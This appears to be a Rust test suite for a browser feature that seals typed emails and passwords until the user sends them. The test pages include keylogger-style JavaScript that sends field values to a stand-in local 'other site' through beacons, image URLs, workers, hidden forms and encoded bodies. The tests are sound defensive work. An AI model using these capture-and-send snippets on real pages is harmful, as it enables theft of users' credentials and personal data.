//! What the user types stays in the page until they send it. The tests type like a user, on a site that
//! speaks to another one: `127.0.0.1` and `localhost` are two sites.

mod closing;
mod switch;
mod visitor;

use std::{
    thread,
    time::{Duration, Instant},
};

use serde_json::json;

use crate::{
    harness::{profile::Profile, wait_until},
    server::{Answer::*, Site},
};

use visitor::ALLOW;
pub use visitor::{EMAIL, allow, page, received, stopped, type_in};

#[test]
fn a_text_does_not_leave_before_the_user_sends_it() {
    let other = Site::start(&[(
        "/frame",
        Page(
            "<script>onmessage = ({ data }) =>
        fetch('/from-its-frame', { method: 'POST', body: data })</script>",
        ),
    )]);
    // Each letter leaves at once, in the handler of the event.
    let html = "<iframe id=frame src='OTHER/frame'></iframe>
        <form onsubmit='event.preventDefault(); post(\"/sent\", field.value)'>
        <input id=field type=email><button id=send>Send</button></form>
        <form id=hidden action='OTHER/hidden' method=post target=nowhere><input name=v></form>
        <iframe name=nowhere></iframe><script>
        const worker = new Worker(URL.createObjectURL(new Blob(['onmessage = ({ data }) => ' +
          'fetch(`OTHER/worker`, { method: `POST`, mode: `no-cors`, body: data })'])));
        field.addEventListener('input', () => {
          const text = field.value;
          if (!text.includes('@') || text.length < 14) return;
          post('/raw', text);
          post('/blob', new Blob([JSON.stringify({ text })]));
          post('/base64', btoa(`x${text}`));
          navigator.sendBeacon('OTHER/beacon', text);
          new Image().src = `OTHER/image?v=${encodeURIComponent(text)}`;
          const request = new XMLHttpRequest();
          request.open('POST', 'OTHER/xhr');
          request.send(text);
          hash(text).then((text) => post('/hash', text));
          zip(text).then((body) => post('/zip', body));
          worker.postMessage(text);
          frame.contentWindow.postMessage(text, '*');
          hidden.elements.v.value = text;
          hidden.submit();
          post(`/ping-${text.length}`, 'field used');
        });</script>";
    let site = Site::start(&[("/", Page(page(&other, html)))]);
    let profile = Profile::new("", json!({}));
    let browser = profile.start();
    let view = browser.open(&site.url("/"));
    view.until("frame.contentWindow.length === 0 && document.readyState === 'complete'");
    other.forget();

    type_in(&view, "#field", EMAIL);
    assert_eq!(stopped(&browser), json!(["localhost", "email"]));
    wait_until("the other requests leave", || {
        other.count(&format!("/ping-{}", EMAIL.len())) == 1
    });
    thread::sleep(Duration::from_millis(700));
    assert_eq!(received(&other), [""; 0]);

    // The user decides: from then on, the text can go where the page wants.
    view.click("#send");
    wait_until("the form leaves", || other.count("/sent") == 1);
    let requests = other.requests();
    let sent = requests.iter().find(|request| request.path == "/sent");
    assert_eq!(sent.unwrap().body, EMAIL.as_bytes());
    browser.close_with_a_text();
}

#[test]
fn a_service_worker_is_held_too() {
    let other = Site::start(&[]);
    let script = "oninstall = () => skipWaiting();
        onactivate = (event) => event.waitUntil(clients.claim());
        onmessage = ({ data }) => fetch('OTHER/worker', { method: 'POST', mode: 'no-cors', body: data })";
    let script = script.replace("OTHER", &other.url_of("localhost", ""));
    let html = "<input id=field type=email><button id=send>Send</button><script>
        navigator.serviceWorker.register('/service.js');
        const share = async () => {
          (await navigator.serviceWorker.ready).active.postMessage(field.value);
          return 'shared';
        };
        send.onclick = share;</script>";
    let site = Site::start(&[
        ("/", Page(page(&other, html))),
        ("/service.js", Script(script.leak())),
    ]);
    let profile = Profile::new("", json!({}));
    let browser = profile.start();
    let view = browser.open(&site.url("/"));
    type_in(&view, "#field", EMAIL);
    assert_eq!(view.eval("share()"), "shared");
    assert_eq!(stopped(&browser), json!(["localhost", "email"]));
    assert_eq!(received(&other), [""; 0]);
    view.click("#send");
    wait_until("the worker speaks", || other.count("/worker") == 1);
    browser.close_with_a_text();
}

#[test]
fn an_address_is_sealed_from_its_start() {
    let other = Site::start(&[]);
    let html = "<input id=field type=email><script>
        field.oninput = () => post('/raw', field.value);</script>";
    let site = Site::start(&[("/", Page(page(&other, html)))]);
    let profile = Profile::new("", json!({}));
    let browser = profile.start();
    let view = browser.open(&site.url("/"));
    type_in(&view, "#field", "c");
    for letter in "ontact@example.org".chars() {
        view.call("Input.insertText", json!({ "text": letter.to_string() }));
    }
    assert_eq!(stopped(&browser), json!(["localhost", "email"]));
    // The word alone is not a secret once the address goes on.
    thread::sleep(Duration::from_millis(1200));
    view.eval("post('/ping', 'contact us').then(() => 0)");
    wait_until("the word leaves", || other.count("/ping") == 1);
    let requests = other.requests().into_iter();
    let texts = requests.filter(|request| request.path == "/raw");
    let mut texts: Vec<_> = texts.map(|request| request.body).collect();
    texts.sort();
    assert_eq!(
        texts,
        ["c", "co", "con", "cont", "conta"].map(str::as_bytes)
    );
    browser.close_with_a_text();
}

#[test]
fn a_page_that_is_left_takes_nothing_away() {
    let other = Site::start(&[]);
    let html = "<input id=field type=password><script>
        addEventListener('pagehide', () => {
          navigator.sendBeacon('OTHER/ping', 'bye');
          navigator.sendBeacon('OTHER/leaving', field.value);
        });</script>";
    let site = Site::start(&[
        ("/", Page(page(&other, html))),
        ("/next", Page("<title>N</title>")),
    ]);
    let profile = Profile::new("", json!({}));
    let browser = profile.start();
    let view = browser.open(&site.url("/"));
    type_in(&view, "#field", "lamp-4821-post");
    browser.open(&site.url("/next"));
    wait_until("the page says goodbye", || other.count("/ping") == 1);
    thread::sleep(Duration::from_millis(500));
    assert_eq!(received(&other), [""; 0]);
    browser.close();
}

#[test]
fn ordinary_pages_still_work() {
    // The form of a bank lives in its own frame, and the button is in the page of the shop.
    let bank = Site::start(&[]);
    let field: &'static str = format!(
        "<input id=card autocomplete=cc-number><script>
         card.oninput = () => fetch('/same-site', {{ method: 'POST', body: card.value }});
         onmessage = () => fetch('{}/bank', {{ method: 'POST', mode: 'no-cors', body: card.value }});</script>",
        bank.url_of("127.0.0.1", "")
    )
    .leak();
    let other = Site::start(&[("/card", Page(field))]);
    let html = "<input id=search type=search><input id=name type=text><button id=pay>Pay</button>
        <iframe id=frame src='OTHER/card' style='width: 300px; height: 80px'></iframe><script>
        search.oninput = () => post('/search', search.value);
        document.querySelector('#name').oninput = ({ target }) => post('/name', target.value);
        pay.onclick = () => frame.contentWindow.postMessage('pay', '*');</script>";
    let site = Site::start(&[("/", Page(page(&other, html)))]);
    let profile = Profile::new("", json!({}));
    let browser = profile.start();
    let address = site.url("/");
    let view = browser.open(&address);
    type_in(&view, "#search", "red shoes for the winter");
    type_in(&view, "#name", "Zoe Martin");
    let card = browser.page(&other.url_of("localhost", "/card"));
    card.eval("card.focus()");
    card.call("Input.insertText", json!({ "text": "4242424242424242" }));
    wait_until("the frame speaks to its own site", || {
        other.count("/same-site") == 1
    });
    wait_until("the texts without a secret leave", || {
        other.count("/search") > 1 && other.count("/name") > 1
    });
    view.click("#pay");
    wait_until("the bank is asked", || bank.count("/bank") == 1);
    assert_eq!(bank.requests()[0].body, b"4242424242424242");
    assert_eq!(browser.get("S.page.sealed"), json!([]));
    browser.close_with_a_text();
}

#[test]
fn the_user_has_the_last_word() {
    let other = Site::start(&[]);
    let html = "<input id=field type=email><script>
        field.oninput = () => field.value.length > 14 && post('/raw', field.value);</script>";
    let site = Site::start(&[("/", Page(page(&other, html)))]);
    let address = site.url("/");
    let profile = Profile::new("", json!({}));
    let browser = profile.start();
    let view = browser.open(&address);
    type_in(&view, "#field", EMAIL);
    stopped(&browser);
    browser.until("S.page.sealed[0].count === 2");
    allow(&browser);
    browser.until("!S.page.sealed.length");
    wait_until("the end of the notice", || {
        if browser.is_native() {
            !browser.has_part("Notice")
        } else {
            browser.get("document.querySelector('.docked-notice')") == json!(null)
        }
    });
    assert_eq!(received(&other), [""; 0]);
    view.call("Input.insertText", json!({ "text": "x" }));
    wait_until("the site is allowed", || other.count("/raw") == 1);
    browser.close_with_a_text();

    // The switch of the blocker for one site also turns this off.
    let profile = Profile::new("", json!({ "unblockedSites": ["127.0.0.1"] }));
    let browser = profile.start();
    other.forget();
    type_in(&browser.open(&address), "#field", EMAIL);
    wait_until("nothing is held", || other.count("/raw") > 1);
    assert_eq!(browser.get("S.page.sealed"), json!([]));
    browser.close_with_a_text();
}

#[test]
fn an_answer_also_counts_for_what_is_being_read() {
    let other = Site::start(&[]);
    // The address is at the end of a message that takes time to read.
    let html = "<input id=field type=email><script>
        const slow = '%2541%5Cu0041\\\\u0025\\\\u0034 UVVKRFJFVkdSMGc9 '.repeat(60_000);
        field.oninput = () => field.value.endsWith('.org') && post('/raw', field.value);
        const late = (count) => { while (count--) post('/late', slow + btoa(field.value)); };</script>";
    let site = Site::start(&[("/", Page(page(&other, html)))]);
    let profile = Profile::new("", json!({}));
    let browser = profile.start();
    let view = browser.open(&site.url("/"));
    type_in(&view, "#field", EMAIL);
    stopped(&browser);
    if browser.is_native() {
        thread::sleep(Duration::from_millis(900));
        browser.aim_at_part("AllowSealed");
    } else {
        browser.interface().aim(ALLOW);
    }
    // The final program reads faster: some are over before the answer.
    view.eval(if cfg!(debug_assertions) {
        "late(1)"
    } else {
        "late(20)"
    });
    thread::sleep(Duration::from_millis(400));
    if browser.is_native() {
        browser.click_again_on_part("AllowSealed");
    } else {
        browser.interface().click(ALLOW);
    }
    wait_until("the site is allowed", || other.count("/late") > 0);
    assert_eq!(browser.get("S.page.sealed"), json!([]));
    browser.close_with_a_text();
}

#[test]
fn only_the_site_on_screen_is_allowed() {
    let other = Site::start(&[]);
    // Both sites receive each text, the second one always last.
    let html = "<input id=field type=email><script>
        const third = 'OTHER'.replace('localhost', 'second.localhost');
        field.oninput = async () => {
          if (field.value.length < 15) return;
          await post('/raw', field.value);
          await fetch(third + '/raw', { method: 'POST', mode: 'no-cors', body: field.value }).catch(() => {});
        };</script>";
    let site = Site::start(&[("/", Page(page(&other, html)))]);
    let profile = Profile::new("", json!({}));
    let browser = profile.start();
    let view = browser.open(&site.url("/"));
    type_in(&view, "#field", EMAIL);
    browser.until("S.page.sealed.length === 2");
    assert_eq!(stopped(&browser), json!(["localhost", "email"]));
    allow(&browser);
    browser.until("S.page.sealed.length === 1");
    other.forget();
    view.call("Input.insertText", json!({ "text": "x" }));
    wait_until("the first site is allowed", || other.count("/raw") == 1);
    browser.until("S.page.sealed[0].count > 2");
    let hosts = other.requests().into_iter().map(|request| request.host);
    assert!(hosts.into_iter().all(|host| host.starts_with("localhost:")));
    browser.close_with_a_text();
}

/// A site that asks for an address first must not get the password with the same answer.
#[test]
fn the_answer_is_only_for_what_the_notice_names() {
    let other = Site::start(&[]);
    let html = "<input id=user type=email><input id=pass type=password><script>
        const both = () => post('/both', JSON.stringify([user.value, pass.value]));
        const address = () => post('/address', user.value);</script>";
    let site = Site::start(&[("/", Page(page(&other, html)))]);
    let profile = Profile::new("", json!({}));
    let browser = profile.start();
    let view = browser.open(&site.url("/"));
    type_in(&view, "#user", EMAIL);
    view.eval("address().then(() => 0)");
    assert_eq!(stopped(&browser), json!(["localhost", "email"]));
    type_in(&view, "#pass", "lamp-4821-post");
    view.eval("both().then(() => 0)");
    browser.until("S.page.sealed[0].kind === 'password'");
    browser.send(
        "answer-sealed",
        json!({ "allow": "localhost", "kind": "email" }),
    );
    browser.until("S.page.sealed.length === 0");
    view.eval("address().then(() => 0)");
    wait_until("the address leaves", || other.count("/address") == 1);
    view.eval("both().then(() => 0)");
    assert_eq!(stopped(&browser), json!(["localhost", "password"]));
    assert_eq!(other.count("/both"), 0);
    browser.close_with_a_text();
}

#[test]
fn a_password_that_starts_like_a_word_blames_nobody() {
    let other = Site::start(&[]);
    let html = "<input id=first type=password><input id=second type=password><script>
        first.oninput = second.oninput = ({ target }) => post('/raw', target.value);</script>";
    let site = Site::start(&[("/", Page(page(&other, html)))]);
    let profile = Profile::new("", json!({}));
    let browser = profile.start();
    let view = browser.open(&site.url("/"));
    for field in ["#first", "#second"] {
        type_in(&view, field, "g");
        for letter in "oogle-2024-xy".chars() {
            view.call("Input.insertText", json!({ "text": letter.to_string() }));
        }
    }
    stopped(&browser);
    // One of the two fields changes, the other still holds the password.
    view.call("Input.insertText", json!({ "text": "z" }));
    thread::sleep(Duration::from_millis(1300));
    other.forget();
    browser.send("answer-sealed", json!({ "allow": null }));
    view.eval("post('/ping?ref=google', 'google').then(() => 0)");
    wait_until("the word leaves", || other.count("/ping?ref=google") == 1);
    assert_eq!(browser.get("S.page.sealed"), json!([]));
    view.eval("post('/late', first.value).then(() => 0)");
    stopped(&browser);
    assert_eq!(received(&other), [""; 0]);
    browser.close_with_a_text();
}

#[test]
fn enter_sends_a_login_to_another_site() {
    let other = Site::start(&[]);
    let html = "<form onsubmit='event.preventDefault();
          post(\"/login\", JSON.stringify([user.value, pass.value]))'>
        <input id=user type=email><input id=pass type=password>
        <button>Log in</button></form>";
    let site = Site::start(&[("/", Page(page(&other, html)))]);
    let profile = Profile::new("", json!({}));
    let browser = profile.start();
    let view = browser.open(&site.url("/"));
    type_in(&view, "#user", EMAIL);
    type_in(&view, "#pass", "lamp-4821-post");
    let enter = |kind: &str| {
        let key = json!({ "type": kind, "key": "Enter", "code": "Enter", "text": "\r",
            "windowsVirtualKeyCode": 13 });
        view.call("Input.dispatchKeyEvent", key);
    };
    enter("keyDown");
    enter("keyUp");
    wait_until("the login arrives", || other.count("/login") == 1);
    let login = json!([EMAIL, "lamp-4821-post"]).to_string();
    assert_eq!(other.requests()[0].body, login.as_bytes());
    assert_eq!(browser.get("S.page.sealed"), json!([]));
    browser.close();
}

#[test]
fn a_large_file_arrives_whole() {
    let other = Site::start(&[]);
    let html = "<input id=field type=email><input id=file type=file><script>
        const send = async (path) => {
          const form = new FormData();
          form.append('file', file.files[0]);
          await fetch(path + '/raw-file', { method: 'POST', mode: 'no-cors', body: file.files[0] });
          await fetch(path + '/form-file', { method: 'POST', mode: 'no-cors', body: form });
          return 'sent';
        };</script>";
    let site = Site::start(&[("/", Page(page(&other, html)))]);
    let profile = Profile::new("", json!({}));
    // No part looks like another one: a cut or a repeat is seen.
    let content: Vec<u8> = (0..2_600_000_u32).flat_map(u32::to_le_bytes).collect();
    let path = profile.data().join("large.bin");
    std::fs::write(&path, &content).unwrap();
    let browser = profile.start();
    let view = browser.open(&site.url("/"));
    type_in(&view, "#field", EMAIL);
    let document = view.call("DOM.getDocument", json!({}));
    let root = &document["root"]["nodeId"];
    let input = view.call(
        "DOM.querySelector",
        json!({ "nodeId": root, "selector": "#file" }),
    );
    let files = json!({ "files": [path], "nodeId": input["nodeId"] });
    view.call("DOM.setFileInputFiles", files);
    assert_eq!(view.eval("send('')"), "sent");
    assert_eq!(
        view.eval(&format!("send('{}')", other.url_of("localhost", ""))),
        "sent"
    );
    for place in [&site, &other] {
        let requests = place.requests();
        let body = |path: &str| {
            let request = requests.iter().find(|request| request.path == path);
            &request.unwrap().body
        };
        assert!(*body("/raw-file") == content);
        let form = body("/form-file");
        let start = form
            .windows(4)
            .position(|bytes| bytes == b"\r\n\r\n")
            .unwrap()
            + 4;
        assert!(form[start..start + content.len()] == content);
    }
    browser.close_with_a_text();
}

#[test]
fn a_page_cannot_slow_the_browser_with_its_messages() {
    let other = Site::start(&[]);
    // Each part opens in several ways, which open again. Compressed, only the search is long.
    let html = "<input id=field type=email><script>
        let sent = 0;
        const heavy = zip('%2541%5Cu0041\\\\u0025\\\\u0034 UVVKRFJFVkdSMGc9 '.repeat(160_000));
        const flood = async () => {
          const body = await heavy;
          for (let i = 0; i < 24; i++) post('/heavy', body).then(() => sent++);
        };
        </script>";
    let site = Site::start(&[("/", Page(page(&other, html)))]);
    let profile = Profile::new("", json!({}));
    let browser = profile.start();
    let view = browser.open(&site.url("/"));
    type_in(&view, "#field", EMAIL);
    view.eval("flood()");
    // Several messages are read at once, sooner or later: only the longest wait shows it.
    let start = Instant::now();
    let mut waits = Vec::new();
    while view.eval("sent") != 24 && start.elapsed() < Duration::from_secs(4) {
        let asked = Instant::now();
        browser.run("zoom-in");
        waits.push(asked.elapsed());
    }
    let longest = waits.iter().max().expect("the messages are long to read");
    assert!(*longest < Duration::from_secs(2), "{longest:?}");
    browser.close_with_a_text();
}
